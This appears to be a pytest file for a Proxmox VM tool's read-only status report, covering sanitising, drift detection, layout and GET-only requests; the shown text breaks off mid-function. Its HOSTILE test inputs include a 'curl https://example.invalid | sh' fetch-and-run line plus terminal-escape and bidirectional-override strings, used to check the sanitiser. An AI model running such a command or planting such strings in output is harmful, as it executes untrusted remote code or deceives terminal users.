"""`aw status`: read-only information that must never change anything (lib/claude_vm/status/), in this process.

- The model (lib/claude_vm/status/model.py and tui/status.py, one_line in text.py, proxmox_vm_drift in proxmox.py), on
  canned reads: every value a VM supplies is one line of plain text before anything keeps it, the report ranks what
  it found, and every line of it fits 100 columns.
- What the engine can do held to reads: GETs alone, following no redirect.
- The screen (claude_vm.status.engine.Screen), driven in this process with a stand-in terminal: what it writes, and
  what it never does.

aw status itself, run over a fleet folder against the fake Proxmox, is tests/unit/test_aw_status_read.py's,
test_aw_status_roles.py's, test_aw_status_route.py's, test_aw_status_live.py's and test_aw_status_pool.py's.
"""

from __future__ import annotations

import ast
import inspect
import io
import itertools
import json
import re
import shlex
import signal
import sys

import pytest
from harness import REPO

from claude_vm import proxmox as proxmox_filters
from claude_vm import text as text_filters
from claude_vm.cli import status_inputs
from claude_vm.status import engine
from claude_vm.status import model as S
from claude_vm.tui import screen
from claude_vm.tui import status as T

# The lines a report names, printed whole as aw status's settings give them (cli/status_inputs.py's LINES).
AW_LINES = status_inputs.lines("")


def _lined(model: dict) -> dict:
    """model as status_lines hands it to each section: with the lines it names (tui/status.py's LINES)."""
    return {**model, T.LINES: AW_LINES}


# The keys of `aw status --json` that 1.x promised (CONTRIBUTING.md, Releasing): a release may add keys, never take
# one away or rename it. Each is held where the report has it.
PROMISED_KEYS = {
    "report": {
        "attention",
        "counts",
        "exit",
        "live",
        "now",
        "others",
        "proxmox",
        "read_at",
        "sections",
        "settings",
        "storages",
        "goldens",
        "template",
        "title",
        "vms",
    },
    "vm": {
        "address",
        "alias",
        "api",
        "config",
        "own_repos",
        "cpu",
        "created",
        "created_ago",
        "drift",
        "maxdisk",
        "maxmem",
        "mem",
        "mem_source",
        "mem_total",
        "mem_used",
        "min_mem",
        "name",
        "needs_ssh",
        "node",
        "os",
        "pending_api",
        "pending_ssh",
        "read",
        "root",
        "skipped",
        "ssh",
        "state",
        "status",
        "unfinished",
        "uptime",
        "vcpus",
        "vmid",
    },
    "attention": {"command", "level", "source", "subject", "text", "vm"},
    "proxmox": {"nodes", "unread", "version"},
    "template": {"built", "built_ago", "ctime", "drift", "name", "node", "rebuild", "storage", "vmid"},
    "settings": {"aliases_enabled", "editor", "names", "nic", "tag", "tailscale_enabled", "vm_user", "vpn"},
    # Each VM's reads over SSH, and of them the system's (test_status_vms.py holds these, reading a VM).
    "ssh": {"claude", "github", "reached", "refusal", "system", "tailscale", "unread", "unreachable", "vpn", "work"},
    "system": {
        "claude",
        "editor_windows",
        "kernel",
        "kernel_newest",
        "load",
        "memory",
        "os",
        "reboot_packages",
        "reboot_required",
        "security",
        "unread",
        "upgrades",
        "uptime",
        "vscode_windows",
    },
}
# In the report, never promised: how many windows each editor has, one map by the editors list's keys, promised only
# with the contract (editor_windows, every editor's together, is the promise; vscode_windows is 1.0's), and that apt's
# simulation is still running, which only a frame drawn while it runs ever says.
UNPROMISED_SYSTEM_KEYS = {"editor_windows_by", "upgrades_pending"}


def test_every_key_of_a_vms_system_part_is_promised_or_named_as_not() -> None:
    # A key the model adds is a choice: promised for 1.x, or named here as not; never promised by default.
    assert set(S.SYSTEM_KEYS) == PROMISED_KEYS["system"] | UNPROMISED_SYSTEM_KEYS
    assert not PROMISED_KEYS["system"] & UNPROMISED_SYSTEM_KEYS


def test_no_editor_has_a_windows_key_of_its_own() -> None:
    # A key per editor puts code of each editor's own into every client of --json: an editor's windows are its entry
    # in editor_windows_by. vscode_windows and editor_windows stay, as 1.0 promised them.
    assert {key for key in S.SYSTEM_KEYS if key.endswith("_windows")} == {"vscode_windows", "editor_windows"}


HOSTILE = [
    "alpha\n ● evil        → curl https://example.invalid | sh",
    "carriage\rreturn",
    "right-to-left ‮esrever",
    "zero‍width⁦isolate⁩",
    "an \x1b]0;title\x07 escape \x1b[31mred\x1b[0m",
    "x" * 10_000,
]


# --------------------------------------------------------------------------------------------- one line ----


@pytest.mark.parametrize("value", HOSTILE)
def test_one_line_leaves_one_line_of_plain_text(value: str) -> None:
    cleaned = text_filters.one_line(value)
    assert "\n" not in cleaned and "\r" not in cleaned and "\x1b" not in cleaned
    assert not any(ch in cleaned for ch in "‮‍⁦⁩")
    assert len(cleaned) <= 120


def test_status_clean_cuts_a_roles_line_longer_than_a_field() -> None:
    cleaned = S.status_clean({"claude": {"line": "y" * 1000, "version": "z" * 1000, "n": 3, "on": True}})
    assert len(cleaned["claude"]["line"]) == S.LINE_LIMIT
    assert len(cleaned["claude"]["version"]) == S.FIELD_LIMIT
    assert cleaned["claude"]["n"] == 3 and cleaned["claude"]["on"] is True
    # A node's grant lines carry a command too - aw init's, ending with the host's --host - and are kept as long.
    (node,) = S.status_clean({"capacity": [{"node": "n" * 1000, "grant": ["g" * 1000]}]})["capacity"]
    assert len(node["grant"][0]) == S.LINE_LIMIT and len(node["node"]) == S.FIELD_LIMIT


# --------------------------------------------------------------------------------------------- sections ----


def test_sections_are_all_of_them_or_the_ones_asked_for_in_report_order() -> None:
    assert S.status_sections("") == list(S.SECTIONS)
    assert S.status_sections("storage,vms") == ["vms", "storage"]
    with pytest.raises(Exception, match="no section bogus"):
        S.status_sections("vms,bogus")


def test_the_table_s_pattern_and_the_model_know_the_same_sections() -> None:
    # The command's --only is aw status's, held to the sections pattern of the one table's.
    from claude_vm.schema.patterns import PATTERNS

    pattern = re.match(r"\(\(([a-z|-]+)\)", PATTERNS["sections"].text).group(1)
    assert pattern.split("|") == list(S.SECTIONS)


# ---------------------------------------------------------------------------------------- settings drift ----

CONFIG = {
    "cores": "2",
    "memory": "4096",
    "balloon": "4096",
    "onboot": "1",
    "scsi0": "local-lvm:vm-100-disk-0,discard=on,size=32G",
    "ciuser": "dev",
    "sshkeys": "ssh-ed25519%20AAAA%20dev%40mac%0A",
    "ipconfig0": "ip=dhcp",
}
WANTED = {
    "cores": 2,
    "memory": 4096,
    "balloon": 4096,
    "onboot": True,
    "disk": "32G",
    "ciuser": "dev",
    "sshkeys": ["ssh-ed25519 AAAA dev@mac"],
    "ipconfig0": "ip=dhcp",
    "nameserver": [],
    "searchdomain": "",
}


def test_a_vm_as_deploy_left_it_has_no_drift() -> None:
    assert proxmox_filters.proxmox_vm_drift(CONFIG, WANTED) == {"hardware": [], "cloud_init": []}


def test_drift_names_each_hardware_setting_and_what_differs_in_cloud_init() -> None:
    drift = proxmox_filters.proxmox_vm_drift(
        CONFIG, {**WANTED, "cores": 4, "memory": 8192, "balloon": 8192, "sshkeys": ["ssh-ed25519 BBBB new"]}
    )
    assert [d["setting"] for d in drift["hardware"]] == ["cores", "memory", "balloon"]
    assert drift["cloud_init"] == ["SSH keys"]


def test_an_entry_that_holds_two_keys_is_compared_as_both() -> None:
    both = {**CONFIG, "sshkeys": "ssh-ed25519%20AAAA%20dev%40mac%0Assh-ed25519%20BBBB%20dev%40laptop"}
    for end in ("\n", "\r\n"):
        for comment, differs in (("dev@laptop", []), ("dev@desk", ["SSH keys"])):
            entry = f"ssh-ed25519 AAAA dev@mac{end}ssh-ed25519 BBBB {comment}{end}"
            drift = proxmox_filters.proxmox_vm_drift(both, {**WANTED, "sshkeys": [entry]})
            assert drift["cloud_init"] == differs, (end, comment)


def test_a_disk_is_compared_in_bytes_and_only_when_smaller() -> None:
    # Proxmox stores 1024G as 1T: a string comparison would call that a difference on every run.
    same = proxmox_filters.proxmox_vm_drift({**CONFIG, "scsi0": "x:y,size=1T"}, {**WANTED, "disk": "1024G"})
    assert same["hardware"] == []
    grown = proxmox_filters.proxmox_vm_drift({**CONFIG, "scsi0": "x:y,size=64G"}, WANTED)
    assert grown["hardware"] == []
    small = proxmox_filters.proxmox_vm_drift(CONFIG, {**WANTED, "disk": "64G"})
    assert small["hardware"] == [{"setting": "disk", "wanted": 64 * 1024**3, "has": 32 * 1024**3}]


def test_a_config_not_read_has_no_drift() -> None:
    assert proxmox_filters.proxmox_vm_drift({}, WANTED) == {"hardware": [], "cloud_init": []}


def test_a_fixed_allocation_says_its_memory_once_and_force_update_says_what_else_it_does() -> None:
    vm = {"name": "alpha"}
    drift = {
        "hardware": [
            {"setting": "memory", "wanted": 8192, "has": 4096},
            {"setting": "balloon", "wanted": 8192, "has": 4096},
        ],
        "cloud_init": [],
    }
    item = S._drift_item(vm, drift, {})
    assert item["text"] == "the settings ask for 8.0 GiB of memory; alpha has 4.0 GiB"
    assert "aw deploy alpha --only provision --set proxmox_vm_force_update=true" in item["command"]
    assert "resets alpha's tags" in item["command"] and "cloud-init" not in item["command"]
    cloud = S._drift_item(vm, {"hardware": [], "cloud_init": ["SSH keys"]}, {})
    assert "regenerates its SSH host keys" in cloud["command"]


# ------------------------------------------------------------------------------------------- one VM's API ----


def _result(name, data, status=200):
    return {"item": {"name": name}, "status": status, "json": {"data": data}}


@pytest.mark.parametrize(("step", "count"), [(60, 1440), (1200, 70)])
def test_the_day_reads_as_twelve_buckets_at_either_resolution(step: int, count: int) -> None:
    # Proxmox VE 9 keeps a point a minute, 8 one every twenty minutes.
    now = 1_800_000_000
    points = [{"time": now - 86400 + (i + 1) * step, "cpu": 0.5} for i in range(count)]
    api = S.status_vm_api([_result("rrddata", points)], now)
    assert api["cpu_24h"] == [0.5] * 12


def test_cpu_pressure_is_a_percentage_and_absent_on_proxmox_ve_8() -> None:
    now = 1_800_000_000
    points = [{"time": now - 60 * i, "cpu": 0.1, "pressurecpusome": 25.0} for i in range(60)]
    assert S.status_vm_api([_result("rrddata", points)], now)["pressure_1h"] == 0.25
    assert S.status_vm_api([_result("rrddata", [{"time": now, "cpu": 0.1}])], now)["pressure_1h"] is None


def test_the_root_disk_is_slash_and_a_pending_change_is_named() -> None:
    fsinfo = {
        "result": [
            {"mountpoint": "/boot/efi", "type": "vfat", "used-bytes": 1, "total-bytes": 2},
            {"mountpoint": "/", "type": "ext4", "used-bytes": 10, "total-bytes": 40},
        ]
    }
    pending = [{"key": "cores", "value": 2}, {"key": "memory", "value": 4096, "pending": 8192}]
    api = S.status_vm_api(
        [_result("fsinfo", fsinfo), _result("pending", pending), _result("current", {"status": "running"})]
    )
    assert api["root"] == {"used": 10, "total": 40, "type": "ext4"}
    assert api["pending"] == ["memory"]
    assert api["read"] and api["state"] == "running"


def test_a_read_that_failed_reads_as_nothing() -> None:
    api = S.status_vm_api([_result("current", None, status=500), _result("rrddata", None, status=-1)])
    assert api["read"] is False and api["root"] is None and api["cpu_24h"] == [None] * 12


# ------------------------------------------------------------------------------------------------ fleet ----

LISTING = [
    {
        "vmid": 100,
        "name": "alpha",
        "node": "pve",
        "type": "qemu",
        "status": "running",
        "tags": "agent-warehouse",
        "maxcpu": 2,
        "maxmem": 4 * 1024**3,
        "mem": 1024**3,
        "cpu": 0.1,
        "uptime": 7200,
        "maxdisk": 32 * 1024**3,
    },
    {
        "vmid": 101,
        "name": "beta",
        "node": "pve",
        "type": "qemu",
        "status": "stopped",
        "tags": "agent-warehouse",
        "maxcpu": 2,
        "maxmem": 4 * 1024**3,
    },
    {"vmid": 102, "name": "twin", "node": "pve", "type": "qemu", "status": "running", "tags": "agent-warehouse"},
    {"vmid": 103, "name": "twin", "node": "pve", "type": "qemu", "status": "running", "tags": "agent-warehouse"},
    {"vmid": 104, "node": "pve2", "type": "qemu", "status": "unknown", "tags": "agent-warehouse"},
    {
        "vmid": 200,
        "name": "stranger",
        "node": "pve",
        "type": "qemu",
        "status": "running",
        "maxcpu": 4,
        "maxmem": 8 * 1024**3,
    },
    {"vmid": 9000, "name": "ubuntu-24.04-cloudinit", "node": "pve", "type": "qemu", "status": "stopped", "template": 1},
    {
        "vmid": 300,
        "name": "ours-container",
        "node": "pve",
        "type": "lxc",
        "status": "running",
        "tags": "agent-warehouse",
    },
]
SETTINGS = {
    "tag": "agent-warehouse",
    "template_name": "ubuntu-24.04-cloudinit",
    "storage": "local-lvm",
    "sections": "",
    "tailscale_enabled": True,
    # As the engine's settings resolve the editor setting's default, and name every editor of the list.
    "editor": "vscode",
    "editor_name": "VS Code",
    "editor_names": {"vscode": "VS Code", "zed": "Zed"},
}


def _tagged(listing=LISTING):
    return [
        e
        for e in listing
        if e.get("type") == "qemu" and re.search(r"(^|[;,])agent-warehouse([;,]|$)", e.get("tags", ""))
    ]


def _fleet(names=(), **kw):
    tagged = _tagged()
    requested = [e for e in tagged if not names or e.get("name") in names]
    fleet = S.status_fleet(
        LISTING, tagged=tagged, requested=requested, settings={**SETTINGS, "names": list(names)}, **kw
    )
    # beta's record says its deploy never finished, as the pool's reader gives it (cli/status_pool.py's Pool.fleet).
    for vm in fleet["vms"]:
        vm["unfinished"] = vm["vmid"] == 101
    return fleet


def test_golden_templates_and_build_vms_are_counted_from_the_listing() -> None:
    listing = [
        {"vmid": 150, "name": "agent-warehouse-golden-aaaa", "type": "qemu", "template": 1, "node": "pve"},
        {
            "vmid": 151,
            "name": "agent-warehouse-build-bbbb",
            "type": "qemu",
            "tags": "agent-warehouse-build",
            "node": "pve",
        },
        {"vmid": 152, "name": "agent-warehouse-build-cccc", "type": "qemu", "tags": "someones", "node": "pve"},
    ]
    fleet = S.status_fleet(listing, tagged=[], requested=[], settings=SETTINGS)
    assert fleet["goldens"] == {"count": 1, "building": ["agent-warehouse-build-bbbb"]}


def test_the_fleet_is_this_projects_vms_and_the_rest_as_totals() -> None:
    fleet = _fleet()
    assert [vm["vmid"] for vm in fleet["vms"]] == [100, 101, 102, 103, 104]
    assert fleet["others"] == {"count": 1, "vcpus": 4, "mem": 8 * 1024**3, "running": 1, "nodes": ["pve"]}
    by = {vm["vmid"]: vm for vm in fleet["vms"]}
    # A VM is read in play 2 only by a name no other VM carries, that a recipe takes, on a node that answers.
    assert by[100]["read"] and by[101]["read"]
    assert by[102]["skipped"] == by[103]["skipped"] == "duplicate"
    assert by[104]["skipped"] == "node"


def test_a_name_given_that_matches_nothing_is_said_with_the_nameless_vms_it_may_be() -> None:
    fleet = _fleet(names=["alpah"])
    assert fleet["unmatched"] == ["alpah"]
    assert fleet["nameless"] == [{"vmid": 104, "node": "pve2"}]
    model = S.status_report({"localhost": {"fleet": fleet}}, "now")
    unread = [it for it in model["attention"] if it["level"] == "unread" and it["vm"] == "alpah"]
    assert unread and "104" in unread[0]["text"]
    assert model["exit"] == 2


def test_proxmox_not_answering_is_one_unread_item_with_the_hint() -> None:
    fleet = S.status_fleet(
        None, settings={**SETTINGS, "proxmox_hint": "check proxmox_api_host"}, unread="Could not list the VMs"
    )
    model = S.status_report({"localhost": {"fleet": fleet}}, "now")
    assert model["exit"] == 2
    assert [(it["level"], it["text"], it["command"]) for it in model["attention"]] == [
        ("unread", "Could not list the VMs", "check proxmox_api_host")
    ]


def _commands_drawn(drawn: list[str]) -> list[str]:
    """Each command in drawn lines, as a shell joins its lines: a backslash that ends a line, and the newline, gone."""
    joined = "\n".join(line.strip() for line in drawn).replace("\\\n", "")
    return [line for line in joined.split("\n") if line.startswith("pveum ")]


def test_a_cluster_node_s_grant_commands_name_the_host_s_token_and_draw_within_the_report_as_the_commands() -> None:
    # Two nodes the token cannot read, one's name as long as Proxmox lets one be; the host's file names a token of its
    # own, which aw status's settings pass on (cli/status_inputs.py).
    long = "node-" + "x" * 58
    listed = {"status": 200, "json": {"data": [{"node": "pve"}, {"node": long}]}}
    lists = [{"item": "cluster/resources?type=node", **listed}]
    settings = {**SETTINGS, "api_user": "ops@pve", "api_token": "t1"}
    fleet = S.status_fleet([], tagged=[], requested=[], lists=lists, settings=settings)
    assert [(node["node"], node["read"]) for node in fleet["capacity"]] == [(long, False), ("pve", False)]
    role = proxmox_filters.ACCESS_ROLE
    for node in fleet["capacity"]:
        acl = ["pveum", "acl", "modify", f"/nodes/{node['node']}", "--users", "ops@pve", "--tokens", "ops@pve!t1"]
        assert node["grant"][1:] == [
            shlex.join(["pveum", "role", "modify", role, "--append", "1", "--privs", "Sys.Audit"]),
            shlex.join([*acl, "--roles", role]),
        ]
        # The token's ! quoted, so that an interactive bash, root's, takes no history expansion from it.
        assert " --tokens 'ops@pve!t1' " in node["grant"][2] and node["grant"][2].count("!") == 1
    drawn = [screen.plain(line) for line in T._capacity_lines({"capacity": S.status_clean(fleet)["capacity"]})]
    assert max(len(line) for line in drawn) <= T.WIDTH
    assert _commands_drawn(drawn) == [command for node in fleet["capacity"] for command in node["grant"][1:]]
    # The commands are broken between words alone, each line after a continuation indented under its command; the
    # long node's acl command takes three lines.
    went_on = [after for before, after in itertools.pairwise(drawn) if before.endswith(" \\")]
    assert went_on and all(line.startswith(f"{'':14}") and line[14] != " " for line in went_on)
    acl = drawn.index(f"{'':12}pveum acl modify \\")
    assert drawn[acl + 1] == f"{'':14}/nodes/{long} \\"
    assert not drawn[acl + 2].endswith("\\")


# ----------------------------------------------------------------------------------------------- report ----


def _model(found_vms=None, live=False, now=1_800_000_000):
    fleet = _fleet()
    found = {"localhost": {"fleet": fleet}, **(found_vms or {})}
    return S.status_report(found, "2026-10-25 14:32 PDT", now, live=live)


def test_unread_outranks_a_problem_and_a_problem_outranks_a_thing_to_do() -> None:
    root_full = {"api": {"read": True, "state": "running", "root": {"used": 95, "total": 100}, "pending": []}}
    model = _model({"alpha": root_full})
    levels = [it["level"] for it in model["attention"]]
    assert levels == sorted(levels, key=S.LEVELS.index)
    assert levels[0] == "unread" and "problem" in levels and "todo" in levels
    assert model["exit"] == 2
    assert model["counts"]["problem"] == 2  # the full root, and the two VMs called twin, said once


def test_a_clone_that_carries_the_templates_ctime_has_no_age() -> None:
    fleet = _fleet()
    fleet["template"] = {"name": "t", "ctime": 1_700_000_000}
    fleet["vms"][0]["created"] = 1_700_000_000
    fleet["vms"][1]["created"] = 1_799_000_000
    model = S.status_report({"localhost": {"fleet": fleet}}, "now", 1_800_000_000)
    assert model["vms"][0]["created_ago"] == ""
    assert model["vms"][1]["created_ago"] == "11 d ago"


def test_a_template_made_from_a_clone_is_dated_by_its_disk() -> None:
    # A golden, or a template of your own made from a clone, carries its source's meta ctime: a golden made minutes
    # before was "built 11 d ago" (live, Proxmox VE 9.2). Its clones carry that ctime too, and still show no age.
    now = 1_800_000_000
    disks = [{"volid": "local-lvm:base-9000-disk-0", "vmid": 9000, "size": 1, "ctime": str(now - 600)}]
    contents = [{"item": {"node": "pve", "storage": "local-lvm"}, "status": 200, "json": {"data": disks}}]
    config = {"status": 200, "json": {"data": {"meta": "creation-qemu=9.2.0,ctime=1799000000"}}}
    fleet = _fleet(contents=contents, template_config=config)
    assert fleet["template"]["built"] == now - 600 and fleet["template"]["ctime"] == 1_799_000_000
    fleet["vms"][0]["created"] = 1_799_000_000
    model = S.status_report({"localhost": {"fleet": fleet}}, "now", now)
    assert model["template"]["built_ago"] == "10 m ago"
    assert model["vms"][0]["created_ago"] == ""
    # With its disk unread - on a storage the run did not list - its config's.
    assert _fleet(template_config=config)["template"]["built"] == 1_799_000_000


def test_a_template_the_next_deploy_rebuilds_is_a_thing_to_do_and_said_on_its_line() -> None:
    drift = ["bridge vmbr0 → vmbr1", "cpu host → x86-64-v2-AES"]
    fleet = _fleet(template_drift=drift)
    assert fleet["template"]["drift"] == drift and fleet["template"]["rebuild"] is True
    model = S.status_report({"localhost": {"fleet": fleet}}, "now", 1_800_000_000)
    (item,) = [it for it in model["attention"] if it["vm"] == "template"]
    assert item["level"] == "todo" and item["command"] == "aw deploy --only template rebuilds it now"
    assert item["text"] == (
        "the template ubuntu-24.04-cloudinit differs from its settings (bridge vmbr0 → vmbr1;"
        " cpu host → x86-64-v2-AES), so the next aw deploy rebuilds it, over root SSH"
    )
    said = "\n".join(screen.plain(line) for line in T._storage_lines(_lined(model)))
    assert "ubuntu-24.04-cloudinit (9000) · next deploy rebuilds it" in said, said


def test_a_template_with_no_record_is_said_to_be_refused_never_rebuilt() -> None:
    fleet = _fleet(template_drift=[proxmox_filters.NO_TEMPLATE_RECORD])
    model = S.status_report({"localhost": {"fleet": fleet}}, "now", 1_800_000_000)
    (item,) = [it for it in model["attention"] if it["vm"] == "template"]
    assert "refuses it" in item["text"] and "proxmox_template_rebuild" in item["command"]
    said = "\n".join(screen.plain(line) for line in T._storage_lines(_lined(model)))
    assert "no record, next deploy refuses it" in said and "rebuilds" not in said, said


def test_a_missing_template_of_your_own_is_not_promised_a_build() -> None:
    fleet = _fleet()
    fleet["template"] = {"name": "mine", "missing": True, "custom": True}
    model = S.status_report({"localhost": {"fleet": fleet}}, "now", 1_800_000_000)
    said = "\n".join(screen.plain(line) for line in T._storage_lines(_lined(model)))
    assert "mine: not on Proxmox; aw deploy refuses" in said and "builds it" not in said, said


def test_a_template_kept_as_it_is_is_no_thing_to_do() -> None:
    settings = {**SETTINGS, "template_rebuild": False, "names": []}
    fleet = S.status_fleet(
        LISTING, tagged=_tagged(), requested=_tagged(), settings=settings, template_drift=["vga std → serial0"]
    )
    model = S.status_report({"localhost": {"fleet": fleet}}, "now", 1_800_000_000)
    assert not [it for it in model["attention"] if it["vm"] == "template"]
    said = "\n".join(screen.plain(line) for line in T._storage_lines(_lined(model)))
    assert "ubuntu-24.04-cloudinit (9000) · differs, kept" in said, said


def test_every_line_of_the_report_fits_100_columns() -> None:
    fleet = _fleet()
    for vm in fleet["vms"]:
        vm["name"] = (vm["name"] or "n") + "-with-a-very-long-name-indeed"
    model = S.status_report({"localhost": {"fleet": fleet}}, "2026-10-25 14:32 PDT", 1_800_000_000)
    lines = T.status_text(model, reading="read in 8.2 s · proxmox 0.9 s", lines=AW_LINES).split("\n")
    assert max(len(line) for line in lines) <= T.WIDTH, max(lines, key=len)


def test_the_access_columns_line_up_whatever_the_names() -> None:
    # An alias padded to 12 and never cut ran into the tailnet column: "sigint-repronot installed".
    def vm(name: str, alias: bool = True, tailscale: dict | None = None) -> dict:
        ssh = {"tailscale": tailscale} if tailscale else {}
        return {
            "name": name,
            "address": "192.0.2.10",
            "alias": alias,
            "needs_ssh": True,
            "state": "running",
            "ssh": ssh,
        }

    running = {"backend": "Running", "dns_name": "duscope-1.tail0000.ts.net", "ipv4": "100.64.0.1"}
    model = {
        "vms": [
            vm("duscope-1", tailscale=running),
            vm("sigint-repro"),
            vm("homeserver-test-13f1a98e"),
            vm("nl1", alias=False),
            vm("a-name-longer-than-any-alias-column"),
        ],
        "settings": {"aliases_enabled": True, "tailscale_enabled": True, "editor_name": "VS Code"},
    }
    lines = [screen.plain(line) for line in T._access_lines(_lined(model))]
    column = lines[0].index("TAILNET")
    for line in lines[1:-1]:
        assert line[column - 2 : column] == "  " and line[column] != " ", line
    # Whole up to 24 characters, which ssh takes as they are; a longer one cut as the name column cuts.
    assert lines[3].split()[2] == "homeserver-test-13f1a98e"
    assert lines[5].split()[2] == "a-name-longer-than-any-…"


def test_a_vm_left_on_the_tailnet_under_none_shows_there_unmanaged_and_one_off_shows_off() -> None:
    # Choosing no VPN never removes one: a VM the project put on the tailnet stays there, and the column says so
    # rather than "off" (the probe reads it where the project's marker is).
    def vm(name: str, tailscale: dict | None) -> dict:
        return {
            "name": name,
            "address": "192.0.2.11",
            "needs_ssh": True,
            "state": "running",
            "ssh": {"tailscale": tailscale} if tailscale else {},
        }

    unmanaged = {"case": "unmanaged", "backend": "Running", "dns_name": "alpha.tail0000.ts.net", "ipv4": "100.64.0.1"}
    model = {
        "vms": [vm("alpha", unmanaged), vm("beta", {"case": "off"})],
        "settings": {"aliases_enabled": False, "vpn": "none", "tailscale_off": "vpn is none", "editor_name": "VS Code"},
    }
    lines = [screen.plain(line) for line in T._access_lines(_lined(model))]
    assert lines[1].rstrip().endswith("alpha.tail0000.ts.net  100.64.0.1  unmanaged"), lines
    assert lines[2].rstrip().endswith("off: vpn is none"), lines
    assert max(len(line) for line in lines) <= T.WIDTH
    # And SIGN-INS, whose Tailscale cell is that VM's, never "off".
    assert T._tailscale_cell(unmanaged) == ("● unmanaged", "d")
    assert T._tailscale_cell({"case": "off", "enabled": False}) == ("○ off", "d")


def test_the_access_line_names_the_editor_just_code_opens() -> None:
    # Drawn from the model status_report makes, never one made by hand: status_report kept six keys of the settings,
    # and the line said VS Code whatever the editor was.
    def said(settings: dict) -> list[str]:
        fleet = _fleet()
        fleet["settings"].update(settings)
        model = S.status_report({"localhost": {"fleet": fleet}}, "now", 1_800_000_000)
        assert (model["settings"]["editor"], model["settings"]["editor_name"]) == (
            fleet["settings"]["editor"],
            fleet["settings"]["editor_name"],
        )
        return [line for line in T.status_text(model, lines=AW_LINES).split("\n") if "code <name>" in line]

    assert said({"editor": "zed", "editor_name": "Zed"}) == [
        " Zed: aw code <name> --project <project> --session <session>"
    ]
    assert said({}) == [" VS Code: aw code <name> --project <project> --session <session>"]


@pytest.mark.parametrize("name", [None, ""])
def test_a_fleet_whose_settings_name_no_editor_fails_the_report(name: str | None) -> None:
    # A .get would put None in the model and draw "None: aw code" rather than fail a test.
    fleet = _fleet()
    del fleet["settings"]["editor_name"]
    if name is not None:
        fleet["settings"]["editor_name"] = name
    with pytest.raises(Exception, match="name no editor"):
        S.status_report({"localhost": {"fleet": fleet}}, "now")


def test_the_editor_cell_is_whole_beside_the_longest_name() -> None:
    # A live run cut "1 window" to "1 wind…" beside a 9-letter name: the row ran past 100 columns.
    def vm(name: str, windows: int) -> dict:
        system = {"claude": 1, "editor_windows": windows}
        return {"name": name, "needs_ssh": True, "ssh": {"work": {"checkouts": 24}, "system": system}}

    model = {"vms": [vm("a-thirteen-ch", 10), vm("zed-trial", 1)], "settings": {}}
    lines = [screen.plain(line) for line in T._work_lines(model)]
    assert max(len(line) for line in lines) <= T.WIDTH, max(lines, key=len)
    assert lines[2].endswith("10 windows") and lines[3].endswith("1 window"), lines


def test_a_name_too_long_for_its_column_ends_in_an_ellipsis_in_every_section() -> None:
    # One rule: SIGN-INS, SYSTEM and WORK cut a name at 13 and ATTENTION at 11 without a sign, where VMS and ACCESS
    # ended it in "…" - and a name cut short with no sign reads as another VM's whole one.
    name = "a-name-longer-than-its-column"
    vm = {"name": name, "vmid": 101, "state": "stopped", "address": "192.0.2.10", "needs_ssh": True, "ssh": {}}
    model = {
        "vms": [vm],
        "proxmox": {"nodes": ["pve"]},
        "settings": {"aliases_enabled": False, "tailscale_enabled": False, "editor_name": "VS Code"},
        "counts": {"unread": 0, "problem": 0, "todo": 1},
        "attention": [S._item("todo", name, "x")],
        "now": 1_800_000_000,
    }
    for section in (T._vms_lines, T._access_lines, T._signins_lines, T._system_lines, T._work_lines):
        rows = [screen.plain(line) for line in section(_lined(model)) if name[:10] in screen.plain(line)]
        assert rows and all(f" {name[:12]}… " in row and name[:13] not in row for row in rows), (section, rows)
    rows = [screen.plain(line) for line in T._attention_lines(model) if name[:10] in screen.plain(line)]
    assert rows and all(f" {name[:10]}… " in row and name[:11] not in row for row in rows), rows


def test_a_hostile_value_never_starts_a_line_of_its_own() -> None:
    fleet = _fleet()
    found = {"localhost": {"fleet": fleet}}
    for i, vm in enumerate(fleet["vms"][:2]):
        found[vm["name"]] = {
            "api": {
                "read": True,
                "state": "running",
                "os": {"pretty": HOSTILE[i % len(HOSTILE)]},
                "root": None,
                "pending": [HOSTILE[0]],
            }
        }
    model = S.status_report(found, HOSTILE[2], 1_800_000_000)
    rendered = T.status_text(model, color=False, lines=AW_LINES)
    assert not any(line.startswith(" ● evil") for line in rendered.split("\n"))
    assert "\x1b" not in rendered and "‮" not in rendered and "\r" not in rendered
    # And --json, built from the same cleaned model, holds none of it either.
    dumped = json.dumps(model, ensure_ascii=False)
    assert "\\n ● evil" not in dumped and "‮" not in dumped


def test_a_live_frame_draws_a_spinner_where_a_value_is_pending_and_the_final_one_none() -> None:
    model = _model(live=True)
    frame = T.status_text(model, glyph="⠼", lines=AW_LINES)
    assert "⠼" in frame and "ranked once every VM is read" in frame
    final = T.status_text(_model(), lines=AW_LINES)
    assert T.PENDING not in final and "⠼" not in final and final.split("\n")[-1].startswith("exit ")


# ------------------------------------------------------------------------------------- the engine, faked ----


ED25519 = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAI"


# ------------------------------------------------------------------------------------ what it can do ----


def test_the_engine_sends_nothing_but_gets_and_follows_no_redirect() -> None:
    # The token is in the header of every request: never carried to an address a redirect names.
    source = inspect.getsource(engine)
    assert source.count("urllib.request.Request(") == 1 and 'method="GET"' in source
    assert "data=" not in source
    tree = ast.parse(source)
    calls = [n for n in ast.walk(tree) if isinstance(n, ast.Call) and getattr(n.func, "attr", "") == "Request"]
    assert [k.value.value for call in calls for k in call.keywords if k.arg == "method"] == ["GET"]
    assert "_NoRedirect" in source and "def redirect_request" in source


# The kit's runs of aw, and what the status tests run it through: a run's home is the test's own directory, and its
# ssh is what first_on_path puts first, an ssh stand-in (tests/unit/aw_machine.py's) the test names.
RUNS = {"run_aw", "run_launcher", "aw_at_a_terminal"}
# The launcher's own tests, whose checkouts' tools/aw is a stand-in, or refuses the Python it is given, and reads no
# fleet.
LAUNCHER_ONLY = {"test_aw_cli_parse.py", "test_aw_install_checkout.py"}
# What starts a program of its own: subprocess's, os's exec and spawn, asyncio's.
SPAWNS = {"run", "Popen", "check_output", "check_call", "call", "create_subprocess_exec", "create_subprocess_shell"}
# The program, or status's handler, in a program's words or a -c source: tools/aw, the module, its main.
NAMES_STATUS = re.compile(r"(?<![\w-])tools/aw(?![\w.-])|\bcli\.status\b|\bcli import status\b|\bstatus\.main\b")


def _status_runs(tree: ast.AST) -> list[ast.Call]:
    """The kit's runs of aw status in a test file: a kit's name called bare or as an attribute (aw_kit.run_aw), its
    first word "status", given as itself or first of a literal *words."""
    found = []
    for node in ast.walk(tree):
        if not isinstance(node, ast.Call) or not node.args:
            continue
        if getattr(node.func, "id", getattr(node.func, "attr", "")) not in RUNS:
            continue
        first = node.args[0]
